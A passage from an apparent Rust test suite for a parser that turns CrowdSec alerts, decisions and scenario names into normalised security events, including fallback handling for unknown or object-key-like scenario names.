            .map(|(_, values)| values.clone())
            .unwrap_or_default()
    };
    assert_eq!(of("target_uri"), ["/a", "/b", "/c"]);
    assert_eq!(of("status"), ["403"]);
    assert_eq!(of("flag"), ["true"]);
    assert_eq!(of("go_slice"), ["[1 2 3]"]);
    assert_eq!(meta.len(), 4);
}

#[test]
fn nothing_from_what_is_no_list() {
    assert!(read_crowdsec_meta(None).is_empty());
    let object = parse(&json!({ "key": "a", "value": "b" }).to_string());
    assert!(read_crowdsec_meta(object.as_ref()).is_empty());
    assert!(read_crowdsec_meta(Some(&JsValue::Null)).is_empty());
}

#[test]
fn a_decisions_every_field() {
    assert_eq!(
        read_crowdsec_decisions(&read(&appsec_outofband_alert())),
        [CrowdSecDecisionReading {
            kind: "ban".into(),
            duration: "3h57m38s".into(),
            origin: "crowdsec".into(),
            scope: "Ip".into(),
            value: "203.0.113.7".into(),
            scenario: "crowdsecurity/crowdsec-appsec-outofband".into(),
            id: "19719904".into(),
            simulated: false,
        }]
    );
    assert!(read_crowdsec_decisions(&read(&json!({ "decisions": "none" }))).is_empty());
}

// ---------- a scenario OneUptime does not know ----------

#[test]
fn is_read_by_its_name_and_medium_when_its_name_says_nothing() {
    let event = normalized(&set(
        docs_ssh_bf_alert(),
        "scenario",
        json!("acme/odd-thing"),
    ));
    assert_eq!(event.severity_name, OcsfSeverity::Medium.as_str());
    assert!(event.mitre_techniques.is_empty());
    assert_eq!(event.rule_name, "acme/odd-thing");
    assert_eq!(attribute(&event, "crowdsec.behavior"), Some("unknown"));
    assert_eq!(attribute(&event, "crowdsec.behavior_from"), Some("name"));
}

#[test]
fn a_scenario_named_like_an_objects_own_key_is_no_hub_scenario() {
    for name in ["constructor", "__proto__", "toString"] {
        let event = normalized(&set(docs_ssh_bf_alert(), "scenario", json!(name)));
        assert_eq!(event.rule_name, name);
        assert_eq!(attribute(&event, "crowdsec.behavior_from"), Some("name"));
    }
}
